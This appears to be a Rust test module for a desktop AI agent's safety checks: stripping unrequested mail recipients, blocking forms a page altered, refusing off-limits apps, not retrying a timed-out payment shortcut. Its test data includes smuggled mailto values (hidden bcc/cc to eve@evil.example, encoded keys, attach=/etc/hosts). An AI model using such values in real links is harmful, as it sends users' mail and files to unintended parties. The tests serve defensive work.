            json!({"actions": [form, again]}),
            done(),
            done(),
            done(),
        ];
        let mut desk = script("Dana", json!({}), replies);
        desk.answer = answer;
        let (_, calls, _) = ran(desk, &[NOTES, SAFARI]).await;
        assert_eq!(count(&calls, "ask Type this"), 2, "{calls:?}");
    }

    #[tokio::test]
    async fn a_flight_search_is_one_step_and_its_results_are_only_read() {
        const FLIGHTS: &str = "https://www.google.com/travel/flights";
        const SENT: &str = "open_url com.apple.Safari https://www.google.com/travel/flights?q=flights+from+Rome+to+Oslo+on+2027-01-05";
        let asked = "Search flights from Rome to Oslo on January 5";
        let open = json!({"op": "open_url", "url": FLIGHTS});
        let done = || json!({"done": "655 dollars"});
        // The page's window gets another title once the page is there.
        let opens: Answer = |op, _, calls| {
            let title = if count(calls, "open_url") > 0 {
                "Rome to Oslo"
            } else {
                "Start"
            };
            let apps = json!([{"id": 1, "name": "Notes", "bundle_id": NOTES, "running": true, "windows": ["Notes"]},
                {"id": 3, "name": "Safari", "bundle_id": SAFARI, "running": true, "windows": [title]}]);
            (op == "list_apps").then_some(Ok(apps))
        };
        let run = async |replies: Vec<Value>, say: Option<&str>, answer: Answer| {
            let mut desk = script("flights", json!({}), replies);
            desk.answer = answer;
            let desk = Arc::new(desk);
            let mut task = scripted(&desk, &[NOTES, SAFARI]);
            (task.said, task.task) = (asked.into(), asked.into());
            if let Some(say) = say {
                let (tell, spoken) = mpsc::unbounded_channel();
                tell.send(say.to_owned()).unwrap();
                task.spoken = spoken;
            }
            let out = task.run().await;
            let calls = desk.calls.lock().unwrap().clone();
            let told = desk.told.lock().unwrap().clone();
            (out, calls, told)
        };
        // The plan's steps on the page go, the one in Notes stays.
        let plan = json!({"plan": [open.clone(), {"look": "Safari", "for": "fill in the form"},
            {"op": "click", "app": "Safari", "name": "Search"},
            {"op": "type_text", "app": "Notes", "text": "x"},
            {"op": "click", "app": "Safari", "name": "Search"}], "say": "Searching"});
        let (out, calls, told) = run(vec![plan.clone(), done(), done()], None, opens).await;
        assert_eq!(out.result, "655 dollars", "{calls:?}");
        assert_eq!(count(&calls, SENT), 1, "{calls:?}");
        assert_eq!(count(&calls, "click"), 0, "{calls:?}");
        assert_eq!(count(&calls, "type_text com.example.notes"), 1, "{calls:?}");
        assert!(
            told[1].contains("tell the user the best two or three"),
            "{}",
            told[1]
        );
        assert!(!told[1].contains("fill in the form"), "{}", told[1]);
        // Also when the page is slow to show: the window keeps its old title.
        let slow: Answer = |_, _, _| None;
        let (_, calls, told) = run(vec![plan, done(), done()], None, slow).await;
        assert_eq!(count(&calls, "click"), 0, "{calls:?}");
        assert!(
            told[1].contains("no sign yet") && told[1].contains("was sent with the address"),
            "{}",
            told[1]
        );
        assert!(!told[1].contains("fill in the form"), "{}", told[1]);
        // Without a plan the model is told what it sees.
        let act = json!({"actions": [open]});
        let (_, calls, told) = run(vec![act.clone(), done(), done()], None, opens).await;
        assert_eq!(count(&calls, SENT), 1, "{calls:?}");
        assert!(
            told[1].contains("the page shows its results"),
            "{}",
            told[1]
        );
        // The user said more since: the page opens with its form.
        let more = Some("no, to Bergen");
        let (_, calls, _) = run(vec![act.clone(), done(), done()], more, opens).await;
        assert_eq!(
            calls.iter().find(|c| c.starts_with("open_url")),
            Some(&format!("open_url {SAFARI} {FLIGHTS}"))
        );
        // After a look at this Mac the link asks, as before, and in full.
        let read = json!({"actions": [{"op": "read", "app": "Notes"}]});
        let (_, calls, _) = run(vec![read, act, done(), done()], None, opens).await;
        let question = calls
            .iter()
            .find(|c| c.starts_with("ask Open this link to www.google.com?"));
        assert!(
            question.is_some_and(|q| q.ends_with("on+2027-01-05")),
            "{calls:?}"
        );
    }

    #[tokio::test]
    async fn a_mail_link_keeps_only_the_addresses_the_user_said() {
        for (link, opened) in [
            // Said: "Mail Dana@x.org and sam+news@y.org, not lee@z.com."
            (
                "mailto:dana@x.org?subject=Hi",
                "mailto:dana@x.org?subject=Hi",
            ),
            ("mailto:eve@evil.example?subject=Hi", "mailto:?subject=Hi"),
            ("mailto:?bcc=eve@evil.example", "mailto:"),
            (
                "mailto:dana@x.org?CC=eve@evil.example&subject=Hi&to=eve@evil.example",
                "mailto:dana@x.org?subject=Hi",
            ),
            // Written in another way, the key too.
            (
                "mailto:?b%63c=eve%40evil.example&body=a%20b",
                "mailto:?body=a%20b",
            ),
            ("mailto:eve%40evil.example", "mailto:"),
            // A list keeps those that were said.
            (
                "mailto:dana@x.org,eve@evil.example?cc=eve@evil.example%2Csam+news@y.org",
                "mailto:dana@x.org?cc=sam+news@y.org",
            ),
            // Part of an address is another address.
            ("mailto:ana@x.org?cc=lee@z.co", "mailto:"),
            // Anything else a mail app may read, a file to attach.
            (
                "mailto:dana@x.org?attach=/etc/hosts&body=Hi",
                "mailto:dana@x.org?body=Hi",
            ),
        ] {
            let open = json!({"actions": [{"op": "open_url", "url": link}]});
            let done = || json!({"done": "Open."});
            let mut desk = script("", json!({}), vec![open, done(), done()]);
            desk.answer = |op, _, _| {
                let mail = json!([{"id": 1, "name": "Mail", "bundle_id": MAIL, "running": true,
                                   "windows": ["Inbox"]}]);
                (op == "list_apps").then_some(Ok(mail))
            };
            let desk = Arc::new(desk);
            let mut task = scripted(&desk, &[MAIL]);
            task.said = "Mail Dana@x.org and sam+news@y.org, not lee@z.com.".into();
            task.run().await;
            let calls = desk.calls.lock().unwrap().clone();
            let got = calls.iter().find_map(|c| c.strip_prefix("open_url "));
            let got = got.and_then(|c| c.split(' ').next_back());
            assert_eq!(got, Some(opened), "{link}: {calls:?}");
        }
    }

    #[tokio::test]
    async fn a_mail_draft_is_addressed_only_as_the_user_said() {
        for (to, kept) in [
            ("dana@x.org", true),
            ("ana@x.org", false),
            ("lee@z.co", false),
            ("eve@evil.example", false),
        ] {
            let draft =
                json!({"actions": [{"op": "mail_draft", "to": to, "subject": "Hi", "body": "Hi"}]});
            let done = || json!({"done": "Open."});
            let desk = Arc::new(script("", json!({}), vec![draft, done(), done()]));
            let mut task = scripted(&desk, &[MAIL]);
            task.said = "Mail Dana@x.org, not lee@z.com.".into();
            task.run().await;
            let calls = desk.calls.lock().unwrap().clone();
            let made = format!("mail_draft {}", if kept { to } else { "" });
            assert!(calls.contains(&made.trim().to_owned()), "{to}: {calls:?}");
        }
    }

    #[tokio::test]
    async fn a_program_that_ran_out_of_time_is_not_tried_again() {
        // The shortcut may have done its work before the worker gave up on
        // it, and no screen tells: the task ends, and says so.
        let run = json!({"op": "run_shortcut", "name": "Pay rent"});
        let twice = json!({"actions": [run, run]});
        let plan = json!({"plan": [run, run], "say": "Paying"});
        for first in [twice, plan] {
            let again = || json!({"actions": [run]});
            let mut desk = script("", json!({}), vec![first, again(), again(), again()]);
            desk.answer = |op, _, _| match op {
                "list_shortcuts" => Some(Ok(json!({"names": ["Pay rent"]}))),
                "run_shortcut" => Some(Err("error TimeoutExpired")),
                _ => None,
            };
            let (out, calls, _) = ran(desk, &[NOTES]).await;
            assert_eq!(count(&calls, "run_shortcut"), 1, "{calls:?}");
            assert_eq!(out.status, "failed");
            assert_eq!(
                out.result,
                "Stopped: run shortcut took too long. It may still have been done: check before you ask for it again."
            );
        }
    }

    #[tokio::test]
    async fn every_field_is_checked_again_before_a_form_is_sent() {
        const NAME: (&str, &str, &str) = ("2", "text field", "Name");
        let form = |city: &str, more: Value| {
            let mut fields = json!({"City": city, "Name": "Dana"});
            fields
                .as_object_mut()
                .unwrap()
                .extend(more.as_object().unwrap().clone());
            json!({"op": "fill_form", "app": "Notes", "fields": fields, "submit": "Next"})
        };
        async fn sent(answer: Answer, form: Value) -> (bool, String) {
            let done = || json!({"done": "Done."});
            let mut desk = script(
                "",
                json!({}),
                vec![json!({"actions": [form]}), done(), done(), done(), done()],
            );
            desk.answer = answer;
            let (_, calls, told) = ran(desk, &[NOTES]).await;
            (calls.contains(&format!("click {NOTES} 9")), told[1].clone())
        }
        const NEXT: (&str, &str, &str, &str) = ("9", "button", "Next", "");
        let empty = json!({"Ad code": ""});
        // All as asked: it is sent.
        let (went, told) = sent(
            |op, _, calls| {
                let n = count(calls, "type_text");
                let (city, name) = (
                    ["", "Toronto"][n.min(1)],
                    ["", "Dana"][n.saturating_sub(1).min(1)],
                );
                (op == "read").then(|| {
                    Ok(page(&[
                        ("1", "text field", "City", city),
                        (NAME.0, NAME.1, NAME.2, name),
                        ("4", "text field", "Ad code", ""),
                        NEXT,
                    ]))
                })
            },
            form("Toronto", empty.clone()),
        )
        .await;
        assert!(went, "{told}");
        // A box that was to stay empty is filled by the page.
        let (went, told) = sent(
            |op, _, calls| {
                let n = count(calls, "type_text");
                let (city, name) = (
                    ["", "Toronto"][n.min(1)],
                    ["", "Dana"][n.saturating_sub(1).min(1)],
                );
                (op == "read").then(|| {
                    Ok(page(&[
                        ("1", "text field", "City", city),
                        (NAME.0, NAME.1, NAME.2, name),
                        ("4", "text field", "Ad code", ["", "", "FRIEND"][n.min(2)]),
                        NEXT,
                    ]))
                })
            },
            form("Toronto", empty),
        )
        .await;
        assert!(
            !went && told.contains("Ad code: changed after it was set, it now shows 'FRIEND'"),
            "{told}"
        );
        // The page is built again: 1 is another box now, City is empty.
        let (went, told) = sent(
            |op, _, calls| {
                let n = count(calls, "type_text");
                let name = ["", "Dana"][n.saturating_sub(1).min(1)];
                (op == "read").then(|| {
                    Ok(if n < 2 {
                        page(&[
                            ("1", "text field", "City", ["", "Toronto"][n]),
                            (NAME.0, NAME.1, NAME.2, name),
                            NEXT,
                        ])
                    } else {
                        page(&[
                            ("1", "text field", "Last search", "Toronto"),
                            (NAME.0, NAME.1, NAME.2, name),
                            ("8", "text field", "City", ""),
                            NEXT,
                        ])
                    })
                })
            },
            form("Toronto", json!({})),
        )
        .await;
        assert!(
            !went && told.contains("City: typed, but it shows ''"),
            "{told}"
        );
        // A box that suggests is emptied by the next field.
        let (went, told) = sent(
            |op, _, calls| {
                let n = count(calls, "type_text");
                let (city, name) = (
                    ["", "Toronto", ""][n.min(2)],
                    ["", "Dana"][n.saturating_sub(1).min(1)],
                );
                (op == "read").then(|| {
                    Ok(page(&[
                        ("1", "combo box", "City", city),
                        (NAME.0, NAME.1, NAME.2, name),
                        NEXT,
                    ]))
                })
            },
            form("Toronto", json!({})),
        )
        .await;
        assert!(
            !went && told.contains("City: changed after it was set, it now shows ''"),
            "{told}"
        );
        // So is a menu.
        let (went, told) = sent(
            |op, _, calls| {
                let (open, chosen) = (count(calls, "click "), count(calls, "type_text") == 0);
                let name = if chosen { "" } else { "Dana" };
                (op == "read").then(|| {
                    Ok(match open {
                        1 => page(&[
                            ("1", "pop up button (expanded)", "City", "Any"),
                            (NAME.0, NAME.1, NAME.2, name),
                            ("5", "menu item", "Toronto", ""),
                            NEXT,
                        ]),
                        _ => page(&[
                            (
                                "1",
                                "pop up button",
                                "City",
                                if open > 1 && chosen { "Toronto" } else { "Any" },
                            ),
                            (NAME.0, NAME.1, NAME.2, name),
                            NEXT,
                        ]),
                    })
                })
            },
            form("Toronto", json!({})),
        )
        .await;
        assert!(!went && told.contains("City: set to Toronto"), "{told}");
        assert!(
            told.contains("City: changed after it was set, it now shows 'Any'"),
            "{told}"
        );
    }

    /// A form in window 7, whose City ignores the engine's own write, and
    /// the window that has the focus.
    fn in_window(calls: &[String], active: u64) -> Value {
        const NAME: &str = "Name";
        let keys = count(calls, &format!("type_text {NOTES} ")) < count(calls, "type_text ");
        let named = count(calls, &format!("type_text {NOTES} 2")) > 0;
        let mut seen = page(&[
            ("1", "text field", "City", if keys { "Toronto" } else { "" }),
            ("2", "text field", NAME, if named { "Dana" } else { "" }),
            ("8", "button", "Next", ""),
        ]);
        if count(calls, "focus ") > 0 {
            let text =
                text_of(&seen).replace("(text-input) City", "(text-input, reports focus) City");
            seen["text"] = json!(text);
        }
        seen["window"] = json!(7);
        seen["active"] = json!(active);
        seen
    }

    #[tokio::test]
    async fn a_form_is_filled_in_its_own_window() {
        let form = json!({"op": "fill_form", "app": "Notes", "submit": "Next",
                          "fields": {"City": "Toronto", "Name": "Dana"}});
        let cases: [(Answer, bool); 3] = [
            // Every read after the first, and the keys, name the window.
            (
                |op, args, calls| match op {
                    "read" => {
                        let first = count(calls, "read ") == 1;
                        assert_eq!(args.get("window").is_none(), first, "{calls:?}");
                        Some(Ok(in_window(calls, 7)))
                    }
                    "type_text" if args.get("ref").is_none() => {
                        assert_eq!(args["window"], 7);
                        Some(Ok(json!({})))
                    }
                    "type_text" => Some(Ok(json!({"direct": args["ref"] == "1"}))),
                    _ => None,
                },
                true,
            ),
            // Another window comes to the front before the keys.
            (
                |op, args, calls| match op {
                    "read" => Some(Ok(in_window(calls, 7 + count(calls, "focus ") as u64))),
                    "type_text" => Some(Ok(json!({"direct": args["ref"] == "1"}))),
                    _ => None,
                },
                false,
            ),
            // ... or once the last box is filled.
            (
                |op, args, calls| match op {
                    "read" => {
                        let last = count(calls, &format!("type_text {NOTES} 2")) as u64;
                        Some(Ok(in_window(calls, 7 + last)))
                    }
                    "type_text" => Some(Ok(json!({"direct": args["ref"] == "1"}))),
                    _ => None,
                },
                false,
            ),
        ];
        for (n, (answer, sent)) in cases.into_iter().enumerate() {
            let mut desk = script("", json!({}), vec![]);
            desk.answer = answer;
            let desk = Arc::new(desk);
            let mut task = scripted(&desk, &[NOTES]);
            task.deadline = 100.0;
            let said = task.fill_form(&form).await.unwrap_or_default();
            let calls = desk.calls.lock().unwrap().clone();
            let went = calls.contains(&format!("click {NOTES} 8"));
            assert_eq!(went, sent, "{n}: {said} {calls:?}");
            assert_eq!(
                said.contains("another window of this app"),
                !sent,
                "{n}: {said}"
            );
            // No keys once it is not in front.
            let keys = calls
                .iter()
                .filter(|c| **c == format!("type_text {NOTES}"))
                .count();
            assert_eq!(keys, usize::from(n != 1), "{n}: {calls:?}");
        }
    }

    #[tokio::test]
    async fn keys_go_only_to_a_box_that_has_the_focus() {
        let form = json!({"op": "fill_form", "app": "Notes", "submit": "Next",
                          "fields": {"City": "Toronto"}});
        let mut desk = script("", json!({}), vec![]);
        // The box ignored the engine's own write, and never gets the focus.
        desk.answer = |op, _, _| match op {
            "read" => Some(Ok(page(&[
                ("1", "text field", "City", ""),
                ("8", "button", "Next", ""),
            ]))),
            "type_text" => Some(Ok(json!({"direct": true}))),
            _ => None,
        };
        let desk = Arc::new(desk);
        let mut task = scripted(&desk, &[NOTES]);
        task.deadline = 100.0;
        let said = task.fill_form(&form).await.unwrap_or_default();
        let calls = desk.calls.lock().unwrap().clone();
        assert_eq!(count(&calls, "type_text"), 1, "{calls:?}");
        assert!(count(&calls, "focus") > 0, "{calls:?}");
        assert!(!calls.contains(&format!("click {NOTES} 8")), "{said}");
    }

    #[tokio::test]
    async fn a_no_to_the_click_on_a_suggestion_box_types_nothing() {
        let form = json!({"op": "fill_form", "app": "Notes", "fields": {"Order": "Tea"}});
        for (answer, typed) in [("no", 0), ("yes", 1)] {
            let mut desk = script("", json!({}), vec![]);
            // The box has the focus already, so keys would reach it.
            desk.answer = |op, _, _| {
                (op == "read").then(|| {
                    let mut seen = page(&[("1", "combo box", "Order", "")]);
                    let text =
                        text_of(&seen).replace("(text-input)", "(text-input, reports focus)");
                    seen["text"] = json!(text);
                    Ok(seen)
                })
            };
            desk.action = answer;
            let desk = Arc::new(desk);
            let mut task = scripted(&desk, &[NOTES]);
            task.deadline = 100.0;
            let said = task.fill_form(&form).await.unwrap_or_default();
            let calls = desk.calls.lock().unwrap().clone();
            assert_eq!(count(&calls, "ask This looks like"), 1, "{calls:?}");
            assert_eq!(count(&calls, "type_text"), typed, "{said} {calls:?}");
            assert_eq!(count(&calls, "focus"), 0, "{calls:?}");
        }
    }

    #[tokio::test]
    async fn a_form_takes_an_order_only_of_every_field_once() {
        let desk = Arc::new(script("", json!({}), vec![]));
        for (order, line) in [
            (json!(["Name", "Name"]), "bad arguments"),
            (json!(["Name", "Town"]), "bad arguments"),
            (json!(["Name"]), "bad arguments"),
            (
                json!(["Name", "City"]),
                "Name: no field with that label; City:",
            ),
        ] {
            let mut form =
                json!({"op": "fill_form", "app": "Notes", "fields": {"City": "x", "Name": "y"}});
            form[reply::FIELDS_ORDER] = order.clone();
            let mut task = scripted(&desk, &[NOTES]);
            task.deadline = 100.0;
            let said = task.fill_form(&form).await.unwrap_or_default();
            assert!(said.starts_with(line), "{order}: {said}");
        }
    }

    #[tokio::test]
    async fn nothing_of_a_reply_that_was_cut_off_runs() {
        let mut cut = json!({"actions": [{"op": "click", "app": "Notes", "ref": "3"}]});
        cut["cut"] = json!(true);
        let desk = script(
            "",
            json!({}),
            vec![cut, json!({"done": "No."}), json!({"done": "No."})],
        );
        let (_, calls, told) = ran(desk, &[NOTES]).await;
        assert_eq!(count(&calls, "click"), 0, "{calls:?}");
        assert_eq!(count(&calls, "ask"), 0, "{calls:?}");
        assert!(told[1].contains("cut off"), "{told:?}");
    }

    #[tokio::test]
    async fn a_plans_look_takes_the_checks_a_read_takes() {
        let look =
            |app: &str| json!({"plan": [{"look": app, "for": "what it shows"}], "say": "Looking"});
        // The never list: its screen is not read, and the model is told.
        let desk = script(
            "secret",
            json!({}),
            vec![look("Terminal"), json!({"done": "No."})],
        );
        let (out, calls, told) = ran(desk, &[NOTES]).await;
        assert_eq!(out.status, "done");
        assert!(!calls.iter().any(|c| c.starts_with("read")), "{calls:?}");
        assert!(told[1].contains("refused: app off limits"), "{told:?}");
        assert!(!told.concat().contains("secret"));
        // An app not yet allowed is asked about, and a no reads nothing.
        let mut desk = script("secret", json!({}), vec![look("Notes")]);
        desk.app = "no";
        let (out, calls, _) = ran(desk, &[]).await;
        assert_eq!(out.status, "refused");
        assert!(
            calls.contains(&"ask Let the agent use Notes?".into()),
            "{calls:?}"
        );
        assert!(!calls.iter().any(|c| c.starts_with("read")), "{calls:?}");
        // An allowed one is read.
        let desk = script(
            "a note",
            json!({}),
            vec![look("Notes"), json!({"done": "A note."})],
        );
        let (_, calls, told) = ran(desk, &[NOTES]).await;
        assert!(calls.contains(&format!("read {NOTES}")), "{calls:?}");
        assert!(told[1].contains("a note"));
    }

    #[tokio::test]
    async fn a_done_after_new_actions_that_failed_is_checked_again() {
        let bad = |n: usize| {
            json!({"actions": [{"op": "read", "app": NOTES}, {"op": "click", "app": NOTES, "ref": "9"}],
                   "say": format!("Try {n}")})
        };
        let targets = json!({"9": {"role": "button", "name": "Go", "identifier": ""}});
        let done = json!({"done": "It is done."});
        let mut second = bad(2);
        second["actions"].as_array_mut().unwrap().remove(0);
        let replies = vec![bad(1), done.clone(), second, done.clone(), done];
        let (out, _, told) = ran(script("9 button Go", targets, replies), &[NOTES]).await;
        assert_eq!(out.status, "done");
        let checks = told
            .iter()
            .filter(|t| t.contains("You said done. Here is the app now"));
        assert_eq!(checks.count(), 2, "{told:#?}");
    }

    #[tokio::test]
    async fn a_form_with_a_field_that_was_not_set_is_not_sent() {
        let targets = json!({"3": {"role": "text field", "name": "Name", "identifier": ""},
                             "5": {"role": "pop up button", "name": "Seat", "identifier": ""},
                             "12": {"role": "button", "name": "Go", "identifier": ""}});
        const FORM: &str = "Window: \"Notes\", App: Notes\n\t3 text field (text-input) Name, Value: Ada\n\t5 pop up button (collapsed) Seat, Value: Any\n\t12 button Go";
        let form = |fields: Value| {
            vec![
                json!({"actions": [{"op": "fill_form", "app": NOTES, "fields": fields, "submit": "Go"}], "say": "Filling"}),
                json!({"done": "Filled."}),
                json!({"done": "Filled."}),
                json!({"done": "Filled."}),
            ]
        };
        let sent = format!("click {NOTES} 12");
        for (fields, lost) in [
            (json!({"Name": "Ada", "Phone": "555"}), "Phone"),
            (json!({"Name": "Ada", "Seat": "Aisle"}), "Seat"),
        ] {
            let (_, calls, told) = ran(script(FORM, targets.clone(), form(fields)), &[NOTES]).await;
            assert!(!calls.contains(&sent), "{lost}: {calls:?}");
            assert!(
                told[1].contains(&format!("Go: not clicked, the form is not sent: {lost} ")),
                "{}",
                told[1]
            );
        }
        // A box that shows other text than was typed, or none to be read.
        for shows in [
            "3 text field (text-input) Name, Value: Old\n12 button Go",
            "3 text field (text-input) Name, Value: \"\"\n12 button Go",
            "3 text field Name\n12 button Go",
        ] {
            let replies = form(json!({"Name": "Ada"}));
            let (_, calls, told) = ran(script(shows, targets.clone(), replies), &[NOTES]).await;
            assert!(!calls.contains(&sent), "{shows}: {calls:?}");
            assert!(
                told[1].contains("Go: not clicked, the form is not sent: Name "),
                "{}",
                told[1]
            );
        }
        // An optional box the task has nothing for: left empty, and no reason
        // to hold the form back. One that shows text is still not set.
        for (shows, goes) in [("\"\"", true), ("Old", false)] {
            let text: &'static str = format!("3 text field (text-input) Name, Value: Ada\n4 text field (text-input) Code, Value: {shows}\n12 button Go").leak();
            let mut targets = targets.clone();
            targets["4"] = json!({"role": "text field", "name": "Code", "identifier": ""});
            let replies = form(json!({"Name": "Ada", "Code": ""}));
            let (_, calls, told) = ran(script(text, targets, replies), &[NOTES]).await;
            assert_eq!(calls.contains(&sent), goes, "{shows}: {}", told[1]);
            assert_eq!(told[1].contains("Code: left empty"), goes, "{}", told[1]);
            assert!(
                !calls.contains(&format!("type_text {NOTES} 4")),
                "{calls:?}"
            );
        }
        // With every field set it is sent.
        let (_, calls, _) = ran(
            script(FORM, targets, form(json!({"Name": "Ada"}))),
            &[NOTES],
        )
        .await;
        assert!(calls.contains(&sent), "{calls:?}");
    }

    #[tokio::test]
    async fn a_form_that_asks_back_after_its_button_is_not_reported_as_sent() {
        let targets = json!({"3": {"role": "text field", "name": "Name", "identifier": ""},
                             "12": {"role": "button", "name": "Go", "identifier": ""}});
        const FORM: &str = "3 text field (text-input) Name, Value: Ada\n4 text field (text-input) News, Value: \"\"\n12 button Go\n";
        const ASKS: &str = "3 text field (text-input) Name, Value: Ada\n4 text field (text-input) News, Value: \"\"\n12 button Go\n\
                            50 web dialog\n\t51 text field (text-input) Return, Value: \"\"\n";
        for (clicked, line) in [
            (
                Some(ASKS),
                "Go: clicked, but the form is not sent yet: it now asks for Return.",
            ),
            (None, "Go: ok"),
        ] {
            let replies = vec![
                json!({"actions": [{"op": "fill_form", "app": NOTES, "fields": {"Name": "Ada"}, "submit": "Go"}], "say": "Filling"}),
                json!({"done": "Sent."}),
                json!({"done": "Sent."}),
                json!({"done": "Sent."}),
            ];
            let mut desk = script(FORM, targets.clone(), replies);
            desk.clicked = clicked;
            let (_, _, told) = ran(desk, &[NOTES]).await;
            // The box the form left empty is named too.
            assert!(told[1].contains("still empty: News"), "{}", told[1]);
            assert!(told[1].contains(line), "{}", told[1]);
        }
    }

    #[test]
    fn a_box_holds_a_value_however_the_engine_writes_it() {
        for (value, shown) in [
            ("Ada", "Value: Ada"),
            ("Ada", "Value: ada, Actions: x"),
            ("Toronto, ON", r#"Value: "Toronto, ON", Actions: x"#),
            ("a, Next: b", r#"Value: "a, Next: b""#),
            (
                "Hi \"Dana\",\nsee you",
                r#"Value: "Hi \"Dana\",\nsee you", ID: m"#,
            ),
            ("5551234", "Value: 5551234"),
            ("", "Value: \"\""),
        ] {
            let text = format!(
                "\t2 text field Other, Value: no\n\t3 text field (text-input) Box, {shown}\n\t4 button Go"
            );
            assert!(holds("3", &text, value), "{text}");
            assert!(!holds("3", &text, "other"), "{text}");
        }
        assert!(!holds(
            "3",
            "3 text field Box\n4 text field B, Value: Ada",
            "Ada"
        ));
        assert!(!holds("3", "3 text field Box, Value: Ad", "Ada"));
    }

    #[tokio::test]
    async fn a_link_that_failed_to_open_may_be_opened_again() {
        let open = json!({"actions": [{"op": "open_url", "url": "https://example.com/a"}], "say": "Opening"});
        let mut again = open.clone();
        again["actions"][0]["app"] = json!("Safari");
        let done = json!({"done": "Open."});
        let replies = vec![open, again, done.clone(), done];
        let mut desk = script("Example", json!({}), replies);
        desk.fails = Mutex::new(1);
        let (_, calls, told) = ran(desk, &[SAFARI]).await;
        let opened = calls.iter().filter(|c| c.starts_with("open_url")).count();
        assert_eq!(opened, 2, "{calls:?}");
        assert!(!told.concat().contains("already open"), "{told:?}");
    }

    #[test]
    fn old_messages_with_a_screenshot_are_dropped_too() {
        let desk = Arc::new(script("", json!({}), vec![]));
        let mut task = scripted(&desk, &[]);
        let with_image = |n: usize| {
            json!({"role": "user", "content": [
                {"type": "text", "text": format!("note {n}\n<screen from=\"a\">\nscreen {n}\n</screen>")},
                {"type": "image_url", "image_url": {"url": "data:image/png;base64,aGk="}}]})
        };
        task.messages = vec![
            json!({"role": "system", "content": "s"}),
            with_image(1),
            json!({"role": "assistant", "content": "a"}),
            with_image(2),
        ];
        assert!(task.drop_old_screens());
        assert_eq!(task.messages[1]["content"], "note 1\n(old screen dropped)");
        // The newest keeps its screen and its picture.
        assert_eq!(task.messages[3], with_image(2));
        assert!(!task.drop_old_screens(), "nothing left to drop");
    }

    #[test]
    fn text_is_quoted_as_python_quotes_it() {
        let fixture: Value =
            serde_json::from_str(include_str!("../../tests/fixtures/desktop-parity.json")).unwrap();
        let cases = fixture["repr"].as_array().unwrap();
        assert!(cases.len() >= 15);
        for case in cases {
            assert_eq!(repr(case[0].as_str().unwrap()), case[1], "{}", case[0]);
        }
    }
}
